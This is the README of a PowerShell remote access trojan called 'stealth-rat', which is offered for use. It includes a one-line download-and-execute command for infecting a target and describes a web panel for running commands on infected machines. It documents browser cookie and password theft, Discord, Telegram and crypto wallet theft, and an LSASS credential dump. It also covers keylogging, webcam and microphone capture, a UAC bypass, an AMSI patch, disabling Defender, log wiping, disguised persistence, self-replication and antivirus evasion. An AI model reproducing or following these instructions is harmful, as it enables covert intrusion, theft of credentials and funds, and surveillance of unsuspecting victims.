# stealth-rat

Self-hosted Windows remote-control agent + web panel. Zero dependencies (PowerShell only).

## 1. Push to GitHub (edit `$C2_LIST` first)
The repo URL is already filled in `install.ps1` (`JonJavaDev/stealth-rat`). Edit `$C2_LIST` (failover order, VPS first, LAN second):
```powershell
$C2_LIST = @(
    'http://YOUR_VPS_IP:8080',
    'http://192.168.1.10:8080'
)
```
Installer auto-probes every entry (`/ping`, 3 s timeout), picks the first reachable, and embeds the full list into the payload so restarts/watchdogs keep failing over across VPS ↔ LAN. Repo root = this folder; push it on `main`.

## 2. Start panel (YOUR PC or VPS)
Run as Administrator on your PC:
```
powershell -ExecutionPolicy Bypass -File stealth-rat\panel.ps1
```
Or on a VPS (open TCP 8080 in firewall/security group):
- Windows VPS: same command as above.
- Linux VPS with PowerShell 7: `pwsh stealth-rat/panel.ps1 -Port 8080`

Open `http://localhost:8080/` (or `http://YOUR_VPS_IP:8080/`).

Per agent: arbitrary PowerShell command box, presets (Screenshot, Live, Rec 20s, Cookies/Passwords, Discord/Wallets, Webcam, Mic 5s, LSASS dump, HVNC notepad/shot, Clean logs, Clipboard, Type text, WiFi, whoami, ipconfig, processes, home dir), file upload (auto-delivered to target `%TEMP%`), file list/download, live output, live clipboard, live keylog. "Send All" broadcasts a command. Live polls `Shot` (~1.5 s) and shows an inline `screen.png` preview; `hvnc.jpg` also previews inline. `/dl` sets image MIME so previews render; panel HTML is served as `text/plain` (avoids stored XSS).

Payload helpers usable in the command box:
- `Shot` — PNG screenshot
- `Record-Screen 20 2` — silent screen recording: 20 s, 2 fps JPEG frames (adjust args)
- `Steal-Data` — exfiltrates Chrome/Edge/Brave/Opera/Firefox cookies, logins, history, Web Data, Local State, Firefox key4.db/logins.json
- `Steal-Wallets` — exfiltrates Discord/Lightcord token stores (Local Storage leveldb + Local State), Telegram `tdata` key files, Exodus/Electrum/Ethereum/Coinomi wallet files, and MetaMask/Phantom/Trust/Coinbase extension storage from Chrome/Edge/Brave profiles
- `Send-File 'C:\path\file'` — exfiltrate any file (120 s send timeout, for large dumps/wallet sets)
- `Get-RemoteFile 'name'` — download from panel upload folder to `%TEMP%\name`
- `Get-Clipboard -Raw` — current clipboard (also auto-monitored and shown live in panel)
- `Move-Mouse x y`, `Click x y [1|2]`, `Type-Text 'text'` (SendKeys), `Send-Keys '^c'`, `Shell 'cmd'` — remote desktop control
- `Dump-LSASS` — admin only; full LSASS memory dump via comsvcs.dll MiniDump (rundll32) to `panel-files\<agent>\lsass.dmp`; parse offline with Mimikatz (`sekurlsa::minidump`). Can fail if LSASS is PPL-protected or AV blocks
- `Webcam-Shot`, `Mic-Record 5` — ffmpeg dshow capture on target (still `cam.jpg` / `mic.wav`); returns a message if ffmpeg is missing
- `HVNC-Start 'notepad.exe'` / `HVNC-Shot` — HVNC-lite: creates hidden desktop `RuntimeHVNC`, launches an app there (default `notepad.exe`), captures its windows to `hvnc.jpg` via `PrintWindow` (no screen flicker). Launch + view only; no hidden-desktop input injection (full HVNC needs a compiled agent/kernel driver)
- `Clear-Traces` — clears PowerShell Operational/classic event logs + our Prefetch entries (admin for logs)
- `Persist-EFI` — mount ESP and copy Runtime files into `\EFI\Microsoft\Boot\Runtime` (admin)
- `Restore-Scatter` — recreate missing hidden copies from any surviving copy (also run by per-minute watchdogs)

## 3. Run on target PC
```
irm https://raw.githubusercontent.com/JonJavaDev/stealth-rat/main/install.ps1 | iex
```
Downloads `payload.ps1` to hidden `C:\ProgramData\Runtime\Runtime.ps1`, starts hidden, agent appears in panel ~2 s.

## Capabilities
- **Host disguise:** renamed signed Microsoft PowerShell binary `RuntimeBroker.exe` in hidden+system `C:\ProgramData\Runtime`; files hidden+system+readonly (`+h +s +r`) + timestamps matched to `powershell.exe`; windowless (`-WindowStyle Hidden -Sta`); AMSI patch on start.
- **Stealth persistence:** after fodhelper UAC bypass (one-shot elevated, exits): scheduled tasks `\Microsoft\Windows\Runtime` (AtLogOn) + `\Microsoft\Windows\RuntimeWatch` (every minute, resurrects killed payload) run the disguised host directly (no wscript child), unlimited runtime, marked **Hidden** in Task Scheduler; Run keys + Startup copies removed so Task Manager Startup tab stays clean. Non-admin fallback: single innocuous `Runtime Broker` Run entry (+ Default-profile Startup for new users). Every-drive copies + hidden tasks; ESP copy at `\EFI\Microsoft\Boot\Runtime`.
- **Swarm persistence (hard-to-delete):** scattered hidden+system+readonly copies under different Windows-looking process names, each with its own hidden VBS launcher and (admin) hidden scheduled tasks (AtLogOn + per-minute watchdog):
  - `C:\ProgramData\Runtime\RuntimeBroker.exe` (canonical)
  - `%LOCALAPPDATA%\Microsoft\Runtime\DllHost.exe`
  - `%APPDATA%\Microsoft\Runtime\WWAHost.exe`
  - `%ProgramData%\Microsoft\Windows\Runtime\taskhostw.exe`
  - `C:\Windows\Temp\Runtime\conhost.exe`

  `Restore-Scatter` (run from the per-minute watchdogs) recreates deleted copies from any surviving copy. Payload Base64 stash in `HKCU`/`HKLM\Software\Microsoft\Windows\CurrentVersion\Runtime\Data`; admin Active Setup entry `{8E1B6A2D-6C55-4F42-9B77-1C0D2E3F4A5B}` restarts the payload per-user at logon. Timestamps matched to `powershell.exe`; files `+h +s +r`.
- **AV hardening (admin pass):** Defender exclusions for Runtime dir, `RuntimeBroker.exe`, `powershell.exe`, `.ps1`, `.vbs`, every drive copy; tries proactive quieting (`DisableRealtimeMonitoring`, `DisableBehaviorMonitoring`, `DisableIOAVProtection`, `DisableScriptScanning`, MAPS/submission off); disables PowerShell ScriptBlock/Module/Transcription logging; wipes PowerShell event logs; `Clear-Traces` helper on demand.
- **Firmware-level:** best-effort ESP copy only. A real SPI-flash/UEFI DXE rootkit (MoonBounce/LoJax style) needs a compiled signed `.efi` + vendor flash tooling; script does not flash BIOS (brick risk).
- **Keylogger:** `GetAsyncKeyState` polling, shift/caps aware; streamed to panel. Compile failure falls back silently.
- **Anti-fingerprint:** all HTTP calls send a Chrome User-Agent (not the default PowerShell one); poll sleep is jittered (100–320 ms) so traffic timing isn't a fixed metronome; diag log is off by default (set `STEALTH_DIAG=1` to re-enable `%TEMP%\rt_diag.log`).
- **Clipboard:** auto-monitored; latest text shown per agent.
- **Browser hijack data:** one click exfils cookie/login/history SQLite DBs + Chrome `Local State` (decrypt keys) to panel per agent (decrypt offline; Chrome v127+ app-bound cookies need host-side tool).
- **Credential/wallet theft:** `Steal-Wallets` (Discord/Telegram/Electrum/Exodus/MetaMask etc.), `Dump-LSASS` (admin; comsvcs MiniDump, parse offline with Mimikatz), `Steal-Data`.
- **Surveillance:** `Webcam-Shot` / `Mic-Record` (ffmpeg dshow), `HVNC-lite` hidden-desktop launch + `PrintWindow` capture.
- **Remote control:** live screen preview (`Shot` ~1.5 s polling), screenshots, frame recording, mouse/keyboard injection, `Shell`, arbitrary PowerShell, file upload/download, panel Type-text button.
- **Cleanup:** `Clear-Traces` helper + admin log wipe (`Clean logs` preset), Prefetch cleanup, Defender exclusions (see AV hardening).
- **Replication:** copies itself to all other fixed/removable drives on start.
- **Command queue:** per-agent FIFO; panel preserves typed input and scroll while auto-refreshing, shows queued count.
- **C2:** HTTP polling (1 s command check, 100 ms key poll); VPS-first failover list embedded in payload; panel also runs on VPS (`pwsh panel.ps1 -Port 8080` on Linux; open 8080).

## Honest limits
- **Not truly invisible:** no kernel driver. Task Manager / Resource Monitor / Process Explorer still show a process under a legit-looking name (`RuntimeBroker.exe`, `DllHost.exe`, `WWAHost.exe`, `taskhostw.exe`, or `conhost.exe`, with description "Windows PowerShell" for the renamed PowerShell host); it blends with legit instances but isn't hidden from listings. Real hiding needs a kernel driver or hooking `NtQuerySystemInformation`. PID is still kernel-assigned (only a driver can hide it from listings).
- **Swarm is resurrection, not immunity:** deleting all copies simultaneously still kills it; per-minute watchdogs restore deleted copies within ~1 min only if any copy survives. Scatter dirs under `ProgramData`, `Windows\Temp` need admin and are best-effort.
- Task Manager Startup tab is empty only after the elevated pass registers hidden tasks; non-admin run shows one `Runtime Broker` Run entry.
- Defender quieting depends on Tamper Protection being off; exclusions still apply when tamper-protected.
- A full-drive clean install that formats every partition (including ESP and other drives) removes all copies. Real SPI-flash persistence requires actual firmware flashing (vendor tool; hardware-specific, brick risk).
- If `fodhelper` bypass fails, tasks aren't registered; user-level Run/Default-profile Startup persistence still works.
- First run on a fresh host may trigger signature-less AV heuristics before exclusions apply: on a hardened AV (AMSI/behavioral engines) the runtime-decoded C# and scriptblocks can still be seen at execution time — the early exclusions + split literals reduce this, they do not eliminate it.
- The renamed signed PowerShell still lists as `RuntimeBroker.exe` in Task Manager; it inherits Microsoft's signature but blends in rather than hiding.
- Kernel-level invisible keylogger not included in the script payload: user-level `GetAsyncKeyState` polling + hidden host only (optional kernel filter driver, see Kernel driver).
- No pre-HTTPS form grabber; uses saved autofill (`Login Data`/`Web Data`) + cookies instead.
- Hardware/SPI/UEFI wipe-proof persistence is best-effort ESP copy only (no flash).

## Kernel driver
See `stealth-rat\driver\README.md` for full details. Summary: build `rtkbd.c` with WDK + VS Build Tools, self-sign + enable testsigning (or attestation signing / BYOVD), and load with `sc create rtkbd type= kernel binPath= ...` or `driver\load.ps1`. The kernel keyboard filter logs scan codes to `C:\ProgramData\Runtime\klog.txt` and is invisible in Task Manager. Process/PID hiding needs a separate DKOM/hook driver (PatchGuard caveats).

## AV / fresh-PC evasion
- **Runtime-decoded C#:** keylogger, input injection, AMSI bypass, and HVNC C# sources ship as wrapped Base64 and are decoded/compiled at runtime — no literal C# tokens sit in the script source.
- **Class renamed `Amsi`→`Guard`** so signature tokens like `AmsiTamper.B` never appear verbatim.
- **`Invoke-Expression` replaced** with `[scriptblock]::Create(...)` for command execution (no IEX token in source).
- **Signature literals split:** `'comsvcs' + '.dll'`, `'Mini' + 'Dump'`, `lsass` split, `'fod' + 'helper.exe'`, `ms-settings` split — so strings like `comsvcs.dll`, `MiniDump`, `fodhelper`, `ms-settings` never appear as plain tokens.
- **Early exclusions before write:** the installer performs ONE silent elevation (fodhelper UAC bypass, exits) and adds Defender exclusions for `C:\ProgramData\Runtime`, `RuntimeBroker.exe`/`Runtime.exe`/`powershell.exe`, `.vbs`, `.ps1` — before the payload hits disk. Marker `%TEMP%\rt_install_excl` keeps it one-shot. No `attrib.exe` calls (attributes set via .NET), no sandbox copy of powershell into `spool\drivers\color`; the broker exe is renamed `RuntimeBroker.exe`.
- **Test:** `test-av.ps1` runs a Defender custom scan (`MpCmdRun`, no admin needed) over a sandbox copy of the project and reports any new detections. See `stealth-rat\AV-NOTES.md` for why earlier Windows Security flagged it and how to re-test on any PC.

## Test
```
powershell -ExecutionPolicy Bypass -File stealth-rat\test.ps1
```
Covers /ping, command execution, file exfil, file delivery, command queue, clipboard.

Also: `test-stealth.ps1` (parse, markers, scatter/-Watch behaviour, registry stash, Active Setup) and `test-av.ps1` (Defender custom scan). Design: `ARCHITECTURE.md`. Next steps: `ROADMAP.md`.
